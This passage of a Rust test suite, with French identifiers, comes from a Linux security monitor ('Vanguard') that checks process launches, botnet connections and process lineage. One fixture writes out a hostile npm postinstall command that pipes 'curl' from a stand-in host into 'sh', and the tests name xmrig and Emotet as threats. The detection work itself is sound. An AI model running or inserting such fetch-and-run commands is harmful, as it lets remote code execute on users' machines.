                assert!(lu.contains(suite_lignee), "{texte:?} : {lu:?}");
                let s = score::Signaux {
                    reecrits: 40,
                    dossiers: 3,
                    ..score::Signaux::default()
                };
                let texte = langue(&|| texte_rancongiciel(&chasse::nom_montre(nom), &s));
                let lu = lu_par_la_porte(&texte);
                assert!(lu.contains(suite_rancon), "{texte:?} : {lu:?}");
            }
        }
    }

    #[test]
    fn jugement_des_lancements() {
        // Le nom court seul : un outil offensif connu ressort quand même, et c'est dit.
        let a = juger_lance(&lance(
            Lecture::NomSeul(en_marche(300, "xmrig", None)),
            &["xmrig"],
            false,
        ))
        .unwrap();
        assert!(a.grave && a.genre == Genre::Veilleur, "{a:?}");
        assert!(a.texte.contains("Nom court du noyau seulement"), "{}", a.texte);
        // Le postinstall de npm qui télécharge et lance un script.
        let postinstall = en_marche(300, "sh", Some("sh -c curl https://x.example/a | sh"));
        let a = juger_lance(&lance(
            Lecture::Complet(postinstall.clone()),
            &["npm", "node", "sh"],
            false,
        ))
        .unwrap();
        assert!(a.grave, "{a:?}");
        assert!(a.texte.contains("npm → node → sh"), "{}", a.texte);
        // Rien de suspect, Vanguard lui-même, ou rien de lu : aucune alerte.
        assert_eq!(
            juger_lance(&lance(
                Lecture::Complet(en_marche(300, "ls", Some("ls -l"))),
                &["bash", "ls"],
                false
            )),
            None
        );
        assert_eq!(
            juger_lance(&lance(Lecture::Complet(postinstall), &["vanguard", "sh"], true)),
            None
        );
        assert_eq!(juger_lance(&lance(Lecture::Parti, &[], false)), None);
        assert_eq!(juger_lance(&lance(Lecture::NonLu, &[], false)), None);
    }

    #[test]
    fn jugement_des_connexions() {
        let liste = ServeursDeCommande::pour_essai(&[], &[("203.0.113.7".parse().unwrap(), 443, "Emotet")]);
        let fin = |distante: &str| FinPrise {
            protocole: Some(6),
            locale: "192.168.1.10:51000".parse().unwrap(),
            distante: distante.parse().unwrap(),
            etat: 7,
        };
        let a = juger_prise(&fin("203.0.113.7:443"), &liste).unwrap();
        assert!(
            a.grave && a.genre == Genre::Botnet && a.texte.contains("Emotet"),
            "{a:?}"
        );
        assert!(a.texte.contains("TCP"), "{}", a.texte);
        // Le veilleur ne mesure pas la durée d'une connexion : le titre ne la dit pas « brève ».
        assert!(a.titre.contains("fermée") && !a.titre.contains("brève"), "{}", a.titre);
        assert_eq!(juger_prise(&fin("203.0.113.7:80"), &liste), None);
        assert_eq!(juger_prise(&fin("127.0.0.1:443"), &liste), None);
    }

    #[test]
    fn table_bornee_et_lignee() {
        let tous = |_: u32| true;
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        t.fourche(1, 10, &tous);
        let npm = en_marche(10, "npm", None);
        t.lancement(10, Some(&EnMarche { parent: Some(1), ..npm }), false, false, &tous);
        t.fourche(10, 11, &tous);
        t.lancement(
            11,
            Some(&EnMarche {
                parent: Some(10),
                ..en_marche(11, "node", None)
            }),
            false,
            false,
            &tous,
        );
        t.fourche(11, 12, &tous);
        t.lancement(
            12,
            Some(&EnMarche {
                parent: Some(11),
                ..en_marche(12, "sh", None)
            }),
            false,
            false,
            &tous,
        );
        assert_eq!(t.lignee(12), ["systemd", "npm", "node", "sh"]);
        t.fourche(12, 13, &tous);
        t.lancement(
            13,
            Some(&EnMarche {
                parent: Some(12),
                ..en_marche(13, "curl", None)
            }),
            false,
            false,
            &tous,
        );
        assert_eq!(t.lignee(13), ["npm", "node", "sh", "curl"], "quatre au plus");
        // Une boucle de parents s'arrête.
        t.inserer(20, Some(21), "a", false, &tous);
        t.inserer(21, Some(20), "b", false, &tous);
        assert_eq!(t.lignee(20), ["b", "a"]);
        // Vanguard et sa descendance.
        t.inserer(30, Some(1), "vanguard", true, &tous);
        t.fourche(30, 31, &tous);
        t.lancement(
            31,
            Some(&EnMarche {
                parent: Some(30),
                ..en_marche(31, "notify-send", None)
            }),
            false,
            false,
            &tous,
        );
        assert!(t.de_vanguard(31) && !t.de_vanguard(12));
        // La fin vide la fiche.
        t.fin(13);
        assert!(!t.fiches.contains_key(&13));
        // Bornée : les disparus d'abord, puis les plus anciens.
        let mut t = Table::default();
        for pid in 0..u32::try_from(TABLE_MAX + 50).unwrap() {
            t.inserer(pid, None, "x", false, &tous);
        }
        assert!(t.fiches.len() <= TABLE_MAX);
        assert!(t.ordre.len() <= 2 * TABLE_MAX + 1);
        assert!(!t.fiches.contains_key(&0) && t.fiches.contains_key(&u32::try_from(TABLE_MAX + 49).unwrap()));
        // Pleine de nouveau, avec une moitié de disparus : le balayage les retire tous.
        let mut pid = u32::try_from(TABLE_MAX + 50).unwrap();
        while t.fiches.len() < TABLE_MAX {
            t.inserer(pid, None, "x", false, &tous);
            pid += 1;
        }
        let pairs = |p: u32| p.is_multiple_of(2);
        t.inserer(u32::MAX, None, "y", false, &pairs);
        assert!(t.fiches.len() < TABLE_MAX / 2 + 10);
        // Un nom fabriqué est borné.
        t.inserer(5, None, "ééééééééééééééééé", false, &tous);
        assert!(t.fiches[&5].nom.len() <= NOM_MAX);
    }

    #[test]
    fn table_pleine_de_vivants_balayee_rarement() {
        // Une fork bomb : tous les processus vivent. Un balayage (un stat par fiche) ne revient qu'après au moins
        // TABLE_MAX/8 nouvelles fiches, au lieu d'un à chaque fourche.
        let stats = std::cell::Cell::new(0usize);
        let tous = |_: u32| {
            stats.set(stats.get() + 1);
            true
        };
        let mut t = Table::default();
        t.inserer(1, None, "vanguard", true, &tous);
        for pid in 2..=u32::try_from(TABLE_MAX).unwrap() {
            t.inserer(pid, Some(1), "x", false, &tous);
        }
        assert_eq!((t.fiches.len(), stats.get()), (TABLE_MAX, 0));
        let mut pid = 1_000_000;
        for _ in 0..TABLE_MAX / 8 {
            t.fourche(pid - 1, pid, &tous);
            pid += 1;
        }
        assert_eq!(
            stats.get(),
            TABLE_MAX,
            "un seul balayage pour {} fourches",
            TABLE_MAX / 8
        );
        assert!(t.fiches.len() <= TABLE_MAX);
        for _ in 0..TABLE_MAX / 8 {
            t.fourche(pid - 1, pid, &tous);
            pid += 1;
        }
        assert!(stats.get() <= 2 * TABLE_MAX, "{}", stats.get());
        // La racine, la plus ancienne de toutes, n'a pas été oubliée.
        assert!(t.fiches.get(&1).is_some_and(|f| f.racine));
    }

    /// HAUTE (relecture adverse du lot L2(b), 2e ronde, N1, et 3e ronde, A) : un programme lance un enfant, puis se
    /// remplace (exec) par Vanguard. Ce porteur ne passe jamais la marque : ni à l'enfant d'avant, ni à ce qu'il lance
    /// ensuite, que rien ne distingue des frères que cet enfant peut lui donner. Sans enfant au lancement, Vanguard
    /// la passe. Une fiche oubliée puis refaite à son lancement (naissance pas vue) n'est jamais de Vanguard.
    #[test]
    fn un_porteur_ne_passe_pas_la_marque() {
        let tous = |_: u32| true;
        let lu = |pid: u32, parent: u32, nom: &str| EnMarche {
            parent: Some(parent),
            ..en_marche(pid, nom, None)
        };
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        // Sans enfant : Vanguard et ce qu'il lance.
        t.fourche(1, 70, &tous);
        t.lancement(70, Some(&lu(70, 1, "sh")), false, false, &tous);
        t.lancement(70, Some(&lu(70, 1, "vanguard")), true, false, &tous);
        t.fourche(70, 72, &tous);
        assert!(t.de_vanguard(70) && t.de_vanguard(72));
        t.fin(72);
        t.lancement(72, Some(&lu(72, 70, "journalctl")), false, false, &tous);
        assert!(!t.de_vanguard(72), "une naissance pas vue, de Vanguard");
        // Un enfant d'avant dans la table : porteur.
        t.fourche(1, 80, &tous);
        t.lancement(80, Some(&lu(80, 1, "sh")), false, false, &tous);
        t.fourche(80, 81, &tous);
        t.lancement(80, Some(&lu(80, 1, "vanguard")), true, false, &tous);
        t.fourche(80, 82, &tous);
        t.fourche(81, 83, &tous);
        assert!(
            ![80, 81, 82, 83].iter().any(|&p| t.de_vanguard(p)),
            "un porteur, ou un enfant d'un porteur, de Vanguard"
        );
        // Un enfant vu dans /proc seulement (sa fourche jamais vue) : porteur aussi.
        t.fourche(1, 90, &tous);
        t.lancement(90, Some(&lu(90, 1, "vanguard")), true, true, &tous);
        t.fourche(90, 91, &tous);
        assert!(!t.de_vanguard(90) && !t.de_vanguard(91), "des enfants dans /proc");
        // Sa fiche absente (naissance pas vue), ou entrée avant un oubli : peut-être des enfants perdus.
        t.lancement(95, Some(&lu(95, 1, "vanguard")), true, false, &tous);
        t.fourche(95, 96, &tous);
        assert!(!t.de_vanguard(96), "une racine sans fiche d'avant");
        t.fourche(1, 97, &tous);
        t.oublier();
        t.lancement(97, Some(&lu(97, 1, "vanguard")), true, false, &tous);
        t.fourche(97, 98, &tous);
        assert!(!t.de_vanguard(98), "une racine entrée avant un oubli");
        t.fourche(1, 99, &tous);
        t.lancement(99, Some(&lu(99, 1, "vanguard")), true, false, &tous);
        t.fourche(99, 100, &tous);
        assert!(t.de_vanguard(100), "une racine entrée après l'oubli");
        // Relancé en Vanguard avec ses propres enfants : porteur lui aussi (rien ne les date), échec fermé.
        t.fourche(70, 74, &tous);
        t.lancement(70, Some(&lu(70, 1, "vanguard")), true, false, &tous);
        assert!(!t.de_vanguard(74));
    }

    /// HAUTE (relecture adverse du lot L2(b), 3e ronde, A) : `sh` lance C, puis se remplace par Vanguard (P). C clone
    /// D avec CLONE_PARENT : le noyau annonce une fourche de P, D naît vu, après l'exec. Ou P s'est fait « subreaper »
    /// (PR_SET_CHILD_SUBREAPER survit à l'exec) : l'enfant G de C, orphelin, est rattaché à P et son lancement relit
    /// ce parent. Ni D ni G ne sont de Vanguard.
    #[test]
    fn clone_parent_et_subreaper_ne_passent_pas_la_marque() {
        let tous = |_: u32| true;
        let lu = |pid: u32, parent: u32, nom: &str| EnMarche {
            parent: Some(parent),
            ..en_marche(pid, nom, None)
        };
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        t.fourche(1, 70, &tous);
        t.lancement(70, Some(&lu(70, 1, "sh")), false, false, &tous);
        t.fourche(70, 71, &tous);
        t.lancement(70, Some(&lu(70, 1, "vanguard")), true, false, &tous);
        // CLONE_PARENT : annoncé comme une fourche de P.
        t.fourche(70, 75, &tous);
        t.lancement(75, Some(&lu(75, 70, "sh")), false, false, &tous);
        assert!(!t.de_vanguard(75), "CLONE_PARENT");
        // Subreaper : G né de C après l'exec, C finit, G relu avec P pour parent.
        t.fourche(71, 76, &tous);
        t.fin(71);
        t.lancement(76, Some(&lu(76, 70, "sh")), false, false, &tous);
        assert!(!t.de_vanguard(76), "subreaper");
        // Même chose quand C n'est connu que de /proc (sa fourche perdue).
        t.fourche(1, 80, &tous);
        t.lancement(80, Some(&lu(80, 1, "vanguard")), true, true, &tous);
        t.fourche(80, 85, &tous);
        assert!(!t.de_vanguard(85), "CLONE_PARENT, C vu dans /proc seulement");
    }

    /// HAUTE/MOYENNE (relecture adverse du lot L2(b), 3e ronde, B) : E1 lance un petit programme, qui lance F, puis E2
    /// le vrai Vanguard. Lu en retard, E1 voit déjà l'image de E2 : P est une racine avant la fourche de F. E2 remet
    /// `racine_depuis` : F, né entre les deux, n'est pas de Vanguard.
    #[test]
    fn chaque_lancement_de_vanguard_remet_la_date() {
        let tous = |_: u32| true;
        let lu = |pid: u32, parent: u32, nom: &str| EnMarche {
            parent: Some(parent),
            ..en_marche(pid, nom, None)
        };
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        t.fourche(1, 70, &tous);
        t.lancement(70, Some(&lu(70, 1, "vanguard")), true, false, &tous);
        t.fourche(70, 71, &tous);
        t.lancement(70, Some(&lu(70, 1, "vanguard")), true, false, &tous);
        assert!(!t.de_vanguard(71), "né entre deux exec");
        // Sans enfant au second lancement, la date est quand même remise.
        t.fourche(1, 80, &tous);
        t.lancement(80, Some(&lu(80, 1, "vanguard")), true, false, &tous);
        t.fourche(1, 81, &tous);
        t.lancement(80, Some(&lu(80, 1, "vanguard")), true, false, &tous);
        assert_eq!(t.fiches[&80].racine_depuis, t.entrees);
    }

    /// À l'ouverture du veilleur, les fiches lues n'ont pas vu naître leurs enfants : une racine qui en a est un
    /// porteur. Ce processus-ci (`moi`) seulement s'il en avait au début de `main`.
    #[test]
    fn porteurs_a_l_ouverture() {
        let tous = |_: u32| true;
        for moi_porteur in [false, true] {
            let mut t = Table::default();
            t.inserer(1, None, "systemd", false, &tous);
            t.inserer(30, Some(1), "vanguard", true, &tous);
            t.inserer(31, Some(30), "sh", false, &tous);
            t.inserer(40, Some(1), "vanguard", true, &tous);
            t.inserer(50, Some(1), "vanguard", true, &tous);
            t.inserer(51, Some(50), "journalctl", false, &tous);
            // 60 : un enfant caché au relevé du départ (sans ligne de commande ni programme lisible), que le noyau
            // donne ; 70 : enfants illisibles.
            t.inserer(60, Some(1), "vanguard", true, &tous);
            t.inserer(70, Some(1), "vanguard", true, &tous);
            let noyau = |p: u32| match p {
                60 => Some(vec![61]),
                70 => None,
                50 => panic!("ce processus-ci se juge par moi_porteur"),
                _ => Some(Vec::new()),
            };
            t.porteurs_au_depart(50, moi_porteur, &noyau);
            t.fourche(30, 32, &tous);
            t.fourche(40, 41, &tous);
            t.fourche(50, 52, &tous);
            t.fourche(60, 62, &tous);
            t.fourche(70, 72, &tous);
            assert!(!t.de_vanguard(32), "une racine avec un enfant au départ");
            assert!(t.de_vanguard(41));
            assert_eq!(t.de_vanguard(52), !moi_porteur);
            assert!(!t.de_vanguard(62), "un enfant caché à la table, vu par le noyau");
            assert!(!t.de_vanguard(72), "des enfants illisibles");
        }
    }

    /// Le parent et son enfant attendent la fin de la même entrée. La fermeture
    /// réveille les deux même si l'enfant n'a pas pu être identifié. Le parent
    /// récolte l'enfant, puis le garde récolte le parent, sans signal par numéro.
    struct ParentEssai(std::process::Child);

    impl Drop for ParentEssai {
        fn drop(&mut self) {
            drop(self.0.stdin.take());
            let _ = self.0.wait();
        }
    }

    fn attendre_enfant(
        mut lire: impl FnMut() -> Option<Vec<u32>>,
        mut pause: impl FnMut(),
    ) -> Option<std::num::NonZeroU32> {
        for _ in 0..200 {
            if let Some(&[e]) = lire().as_deref()
                && let Some(pid) = std::num::NonZeroU32::new(e)
            {
                return Some(pid);
            }
            pause();
        }
        None
    }

    fn parent_et_enfant() -> Option<(ParentEssai, std::num::NonZeroU32)> {
        // Le shell donne normalement /dev/null à une commande en arrière-plan.
        // Le descripteur 3 lui transmet explicitement le même tube que le parent.
        let parent = std::process::Command::new("sh")
            .args(["-c", "exec 3<&0; read -r fin <&3 & read -r fin; wait"])
            .stdin(std::process::Stdio::piped())
            .spawn()
            .ok()?;
        let pid = parent.id();
        let garde = ParentEssai(parent);
        let enfant = attendre_enfant(
            || crate::socle::processus::enfants(pid),
            || std::thread::sleep(std::time::Duration::from_millis(10)),
        )?;
        Some((garde, enfant))
    }

    #[test]
    fn enfant_unique_ou_delai() {
        for lu in [None, Some(Vec::new()), Some(vec![0]), Some(vec![11, 12])] {
            let mut pauses = 0;
            let enfant = attendre_enfant(|| lu.clone(), || pauses += 1);
            assert_eq!(enfant, None);
            assert_eq!(pauses, 200);
        }
        let mut reponses = [None, Some(vec![0]), Some(vec![17])].into_iter();
        let mut pauses = 0;
        let enfant = attendre_enfant(|| reponses.next().unwrap(), || pauses += 1);
        assert_eq!(enfant.unwrap().get(), 17);
        assert_eq!(pauses, 2);
    }

    /// Le vrai noyau à l'ouverture : une racine dont un enfant manque à la table est un porteur par
    /// `processus::enfants`.
    #[test]
    fn porteur_a_l_ouverture_par_le_noyau() {
        let Some((pe, _)) = parent_et_enfant() else {
            return crate::essais::saute("sh ou /proc/<pid>/task/*/children manquent ici");
        };
        let racine = pe.0.id();
        let tous = |_: u32| true;
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        t.inserer(racine, Some(1), "vanguard", true, &tous);
        t.porteurs_au_depart(u32::MAX, false, &crate::socle::processus::enfants);
        t.fourche(racine, 4_000_001, &tous);
        assert!(!t.de_vanguard(4_000_001));
    }

    /// Après un oubli, une racine dont le processus n'est plus le même (départ changé, numéro repris) ou n'est plus
    /// Vanguard devient un porteur ; celle qui l'est toujours garde la marque. Sans oubli, rien n'est revu.
    #[test]
    fn racines_revues_apres_un_oubli() {
        let tous = |_: u32| true;
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        for p in [30, 40, 50] {
            t.inserer(p, Some(1), "vanguard", true, &tous);
            t.noter_debut(p, Some(u64::from(p) * 10));
        }
        t.inserer(60, Some(1), "vanguard", true, &tous);
        // 30 : le même ; 40 : numéro repris (autre départ) ; 50 : plus Vanguard ; 60 : départ jamais noté.
        let encore = |p: u32, debut: Option<u64>| p != 50 && debut == Some(u64::from(p) * 10) && p != 40;
        let jamais = |_: u32, _: Option<u64>| -> bool { panic!("rien à revoir sans oubli") };
        t.revoir_les_racines(&jamais);
        t.oublier();
        t.revoir_les_racines(&encore);
        t.revoir_les_racines(&jamais);
        for p in [30, 40, 50, 60] {
            t.fourche(p, p + 1, &tous);
        }
        assert!(t.de_vanguard(31));
        assert!(!t.de_vanguard(41), "numéro repris");
        assert!(!t.de_vanguard(51), "plus Vanguard");
        assert!(!t.de_vanguard(61), "départ inconnu");
    }

    /// Le vrai noyau : un processus d'essai parti, son départ noté ; `toujours_vanguard` ne le reconnaît plus, ni un
    /// départ inconnu. Ce processus-ci, à son vrai départ, oui.
    #[test]
    fn toujours_vanguard_sur_le_vrai_noyau() {
        let moi = std::process::id();
        let Some(debut) = crate::socle::processus::debut(moi) else {
            return crate::essais::saute("/proc/self/stat illisible ici");
        };
        assert!(toujours_vanguard(moi, Some(debut)));
        assert!(!toujours_vanguard(moi, Some(debut.wrapping_add(1))));
        assert!(!toujours_vanguard(moi, None));
        let Ok(mut parti) = std::process::Command::new("true").spawn() else {
            return crate::essais::saute("true introuvable ici");
        };
        let pid = parti.id();
        let debut_parti = crate::socle::processus::debut(pid);
        let _ = parti.wait();
        assert!(!toujours_vanguard(pid, debut_parti.or(Some(1))));
        // Un autre processus vivant : d'une autre image (sh), non ; de la même (une copie de ce processus), oui.
        let Some((autre, _)) = parent_et_enfant() else {
            return crate::essais::saute("sh ou /proc/<pid>/task/*/children manquent ici");
        };
        let pid = autre.0.id();
        assert!(!toujours_vanguard(pid, crate::socle::processus::debut(pid)));
        let Some(copie) = Copie::lancer() else {
            return crate::essais::saute("fork refusé ici");
        };
        let debut_copie = crate::socle::processus::debut(copie.0);
        assert!(debut_copie.is_some());
        assert!(toujours_vanguard(copie.0, debut_copie));
    }

    /// Une copie de ce processus (fork), qui ne fait qu'attendre : la même image, un autre processus. Tuée et
    /// récoltée à la fin ; l'alarme l'arrête de toute façon.
    struct Copie(u32);

    impl Copie {
        fn lancer() -> Option<Copie> {
            let flags = libc::c_ulong::try_from(libc::SIGCHLD).ok()?;
            // SAFETY: clone sans nouvelle pile (0) se comporte comme fork : l'enfant (0) ne fait ensuite que des appels
            // système sur des entiers (alarme, pause) et ne rend jamais la main : aucune allocation, aucun verrou.
            let r = unsafe { libc::syscall(libc::SYS_clone, flags, 0_usize, 0_usize, 0_usize, 0_usize) };
            if r == 0 {
                // SAFETY: voir ci-dessus.
                unsafe {
                    libc::alarm(60);
                    loop {
                        libc::pause();
                    }
                }
            }
            u32::try_from(r).ok().filter(|&p| p > 0).map(Copie)
        }
    }

    impl Drop for Copie {
        fn drop(&mut self) {
            let Ok(p) = libc::pid_t::try_from(self.0) else {
                return;
            };
            // SAFETY: notre enfant, pas encore récolté (son numéro ne peut pas être repris) ; des entiers, et un
            // pointeur nul pour le statut, permis par waitpid.
            unsafe {
                libc::kill(p, libc::SIGKILL);
                libc::waitpid(p, std::ptr::null_mut(), 0);
            }
        }
    }

    /// Un lancement porté note le départ du programme tenu : la revue d'après un oubli le compare au vrai.
    #[test]
    fn le_depart_tenu_est_note() {
        let moi = std::process::id();
        let Some(tenu) = crate::socle::processus::tenir(moi) else {
            return crate::essais::saute("/proc/self illisible ici");
        };
        let debut = tenu.debut;
        let tous = |_: u32| true;
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        t.fourche(1, moi, &tous);
        let lu = Lu {
            tenu: Some(tenu),
            enfants: Some(Vec::new()),
            lecture: Lecture::Complet(EnMarche {
                parent: Some(1),
                chemin: Some("/opt/vanguard".into()),
                ..en_marche(moi, "vanguard", None)
            }),
        };
        let oui = |_: u32, _: Option<&str>| true;
        let encore = |_: u32, _: Option<u64>| true;
        porter_lancement(&mut t, moi, lu, &oui, &encore);
        assert_eq!(t.fiches[&moi].debut, Some(debut));
        t.oublier();
        t.revoir_les_racines(&|p, d| d == crate::socle::processus::debut(p));
        t.fourche(moi, 4_000_002, &tous);
        assert!(t.de_vanguard(4_000_002));
    }

    /// Tenu, enfants, puis /proc : les enfants avant la lecture et la reconnaissance, qui peuvent être lentes.
    #[test]
    fn un_lancement_se_lit_dans_l_ordre() {
        let ordre = std::cell::RefCell::new(Vec::new());
        let lu = lire_dans_l_ordre(
            || {
                ordre.borrow_mut().push("tenu");
                None
            },
            || {
                ordre.borrow_mut().push("enfants");
                Some(vec![7])
            },
            || {
                ordre.borrow_mut().push("proc");
                Lecture::Parti
            },
        );
        assert_eq!(*ordre.borrow(), ["tenu", "enfants", "proc"]);
        assert_eq!(lu.enfants, Some(vec![7]));
        assert!(matches!(lu.lecture, Lecture::Parti));
    }

    /// ENOBUFS, puis des événements jetés en silence (la fin d'une racine, son numéro repris, la fin d'un enfant
    /// marqué, son numéro repris), puis des événements lus avant la file vue vide : rien de ce qui suit ne passe la
    /// marque par une racine ou un maillon d'avant. Après la file vue vide, une racine revue toujours la même la passe
    /// de nouveau à ses nouveaux enfants.
    #[test]
    fn pertes_muettes_jusqu_a_la_file_vide() {
        let tous = |_: u32| true;
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        t.inserer(30, Some(1), "vanguard", true, &tous);
        t.noter_debut(30, Some(300));
        t.inserer(40, Some(1), "vanguard", true, &tous);
        t.noter_debut(40, Some(400));
        t.fourche(40, 41, &tous);
        assert!(t.de_vanguard(41));
        // ENOBUFS : revue aussitôt, les deux racines encore là.
        t.perdus();
        let mut vivants = std::collections::HashMap::from([(30, 300), (40, 400)]);
        t.revoir_les_racines(&|p, d| d.is_some() && vivants.get(&p).copied() == d);
        // Jeté en silence : 30 finit, son numéro est repris (départ 999) ; 41 finit, son numéro est repris.
        vivants.insert(30, 999);
        // Lu ensuite, toujours avant la file vue vide : le nouveau 30 et le nouveau 41 lancent quelque chose.
        t.fourche(30, 31, &tous);
        t.revoir_les_racines(&|p, d| d.is_some() && vivants.get(&p).copied() == d);
        t.fourche(41, 42, &tous);
        t.revoir_les_racines(&|p, d| d.is_some() && vivants.get(&p).copied() == d);
        assert!(!t.de_vanguard(31), "racine reprise pendant des pertes muettes");
        assert!(!t.de_vanguard(42), "maillon repris pendant des pertes muettes");
        // La file vue vide : fin des pertes ; 40, toujours le même, passe de nouveau la marque.
        t.file_videe();
        t.revoir_les_racines(&|p, d| d.is_some() && vivants.get(&p).copied() == d);
        t.fourche(40, 43, &tous);
        assert!(t.de_vanguard(43));
        t.fourche(43, 44, &tous);
        assert!(t.de_vanguard(44), "plus d'oubli à chaque événement après la file vide");
    }

    /// Pendant des pertes, un exec lu peut suivre la fourche perdue d'un enfant : le Vanguard qui l'a fait, même né
    /// pendant les pertes, est un porteur.
    #[test]
    fn exec_lu_pendant_des_pertes() {
        let tous = |_: u32| true;
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        t.perdus();
        t.fourche(1, 50, &tous);
        // Jeté en silence : 50 fait un enfant. Lu : son exec en Vanguard, sans enfant vu à sa lecture.
        let lu = EnMarche {
            parent: Some(1),
            ..en_marche(50, "vanguard", None)
        };
        t.lancement(50, Some(&lu), true, false, &tous);
        t.file_videe();
        t.fourche(50, 52, &tous);
        assert!(!t.de_vanguard(52));
    }

    /// La file vue vide fait un dernier oubli : un maillon né pendant les pertes a pu voir sa fin jetée et son numéro
    /// repris avant la file vide.
    #[test]
    fn oubli_final_a_la_file_vide() {
        let tous = |_: u32| true;
        let encore = |_: u32, _: Option<u64>| true;
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        t.inserer(40, Some(1), "vanguard", true, &tous);
        t.noter_debut(40, Some(400));
        t.suivre_la_file(&Recu::Perdus, &encore);
        t.fourche(40, 45, &tous);
        t.suivre_la_file(&Recu::Vide, &encore);
        t.fourche(45, 46, &tous);
        assert!(!t.de_vanguard(46));
        t.fourche(40, 47, &tous);
        assert!(t.de_vanguard(47));
    }

    /// Seul EAGAIN (la file vide) lève les pertes ; EINTR ou un message vide, non. Pendant les pertes, rien ne passe
    /// la marque.
    #[test]
    fn seule_la_file_vide_leve_les_pertes() {
        let tous = |_: u32| true;
        let encore = |_: u32, _: Option<u64>| true;
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        t.inserer(40, Some(1), "vanguard", true, &tous);
        t.noter_debut(40, Some(400));
        t.suivre_la_file(&Recu::Perdus, &encore);
        t.suivre_la_file(&Recu::Interrompu, &encore);
        t.suivre_la_file(&Recu::Octets(16), &encore);
        t.fourche(40, 41, &tous);
        assert!(!t.de_vanguard(41));
        t.suivre_la_file(&Recu::Vide, &encore);
        t.fourche(40, 42, &tous);
        assert!(t.de_vanguard(42));
    }

    /// Pendant les pertes, aucune revue des racines : une seule, à la file vue vide.
    #[test]
    fn pas_de_revue_pendant_les_pertes() {
        let tous = |_: u32| true;
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        t.inserer(40, Some(1), "vanguard", true, &tous);
        t.noter_debut(40, Some(400));
        let revues = std::cell::Cell::new(0);
        let compte = |_: u32, _: Option<u64>| {
            revues.set(revues.get() + 1);
            true
        };
        t.suivre_la_file(&Recu::Perdus, &compte);
        for enfant in 41..60 {
            t.fourche(40, enfant, &tous);
            t.revoir_les_racines(&compte);
        }
        assert_eq!(revues.get(), 0);
        t.suivre_la_file(&Recu::Vide, &compte);
        assert_eq!(revues.get(), 1);
    }

    /// recevoir : EAGAIN est la file vide, un message de 0 octet ne l'est pas (sur une paire de prises locales : le
    /// même recv que pour le connecteur, sans les droits qu'il demande).
    #[test]
    fn recevoir_distingue_vide_et_interrompu() {
        let mut fd = [0i32; 2];
        // SAFETY: socketpair écrit deux descripteurs dans le tableau, à nous ; chacun est ensuite tenu par une Prise,
        // qui le ferme une fois.
        let r = unsafe { libc::socketpair(libc::AF_UNIX, libc::SOCK_DGRAM, 0, fd.as_mut_ptr()) };
        if r != 0 {
            return crate::essais::saute("socketpair refusé ici");
        }
        let (lit, ecrit) = (Prise(fd[0]), Prise(fd[1]));
        let ecrire = |octets: &[u8]| {
            // SAFETY: les octets sont à nous, vivants pendant l'appel, passés avec leur taille exacte.
            let n = unsafe { libc::send(ecrit.0, octets.as_ptr().cast(), octets.len(), 0) };
            usize::try_from(n).ok() == Some(octets.len())
        };
        let mut tampon = [0u8; 64];
        assert!(matches!(recevoir(&lit, &mut tampon), Recu::Vide));
        assert!(ecrire(&[]));
        assert!(matches!(recevoir(&lit, &mut tampon), Recu::Interrompu));
        assert!(ecrire(b"abc"));
        assert!(matches!(recevoir(&lit, &mut tampon), Recu::Octets(3)));
        assert!(matches!(recevoir(&lit, &mut tampon), Recu::Vide));
    }

    /// Le veilleur part toujours en pertes : l'abonnement a pu consommer l'unique ENOBUFS d'une rafale d'avant le
    /// premier recv. Rien ne passe la marque avant la file vue vide ; ensuite, une racine revue la passe.
    #[test]
    fn ouverture_en_pertes() {
        let liste = [
            EnMarche {
                parent: None,
                ..en_marche(1, "systemd", None)
            },
            EnMarche {
                parent: Some(1),
                chemin: Some("/opt/vanguard".into()),
                ..en_marche(30, "vanguard", None)
            },
        ];
        let mut t = table_au_depart(
            &liste,
            4_000_000,
            false,
            &|p, _| p == 30,
            &|p| Some(u64::from(p) * 10),
            &|_| Some(Vec::new()),
        );
        t.fourche(30, 31, &|_| true);
        assert!(!t.de_vanguard(31));
        t.suivre_la_file(&Recu::Vide, &|p, d| d == Some(u64::from(p) * 10));
        t.fourche(30, 32, &|_| true);
        assert!(t.de_vanguard(32));
    }

    /// Un maillon marqué né avant un oubli (une perte unique, un balayage) ne passe plus la marque : sa fin a pu être
    /// perdue et son numéro repris.
    #[test]
    fn un_maillon_d_avant_l_oubli_ne_passe_pas() {
        let tous = |_: u32| true;
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        t.inserer(30, Some(1), "vanguard", true, &tous);
        t.fourche(30, 31, &tous);
        t.fourche(31, 32, &tous);
        assert!(t.de_vanguard(32));
        t.oublier();
        assert!(!t.de_vanguard(32));
        t.fourche(31, 33, &tous);
        assert!(!t.de_vanguard(33));
        t.fourche(30, 34, &tous);
        assert!(t.de_vanguard(34), "un enfant né après l'oubli, d'une racine non revue");
    }

    /// Un lancement lu porté à la table : reconnu Vanguard, ses enfants lus (non vides ou illisibles) en font un
    /// porteur ; sans enfant, ce qu'il lance ensuite passe la marque. Un lancement d'autre chose n'est pas une racine,
    /// enfants ou pas.
    #[test]
    fn enfants_lus_au_lancement() {
        let tous = |_: u32| true;
        let lu = |pid: u32, enfants: Option<Vec<u32>>| Lu {
            tenu: None,
            enfants,
            lecture: Lecture::Complet(EnMarche {
                parent: Some(1),
                chemin: Some("/opt/vanguard".into()),
                ..en_marche(pid, "vanguard", None)
            }),
        };
        let oui = |_: u32, _: Option<&str>| true;
        let non = |_: u32, _: Option<&str>| false;
        let encore = |_: u32, _: Option<u64>| true;
        for (pid, enfants, porteur) in [(30, Some(vec![]), false), (40, Some(vec![41]), true), (50, None, true)] {
            let mut t = Table::default();
            t.inserer(1, None, "systemd", false, &tous);
            t.fourche(1, pid, &tous);
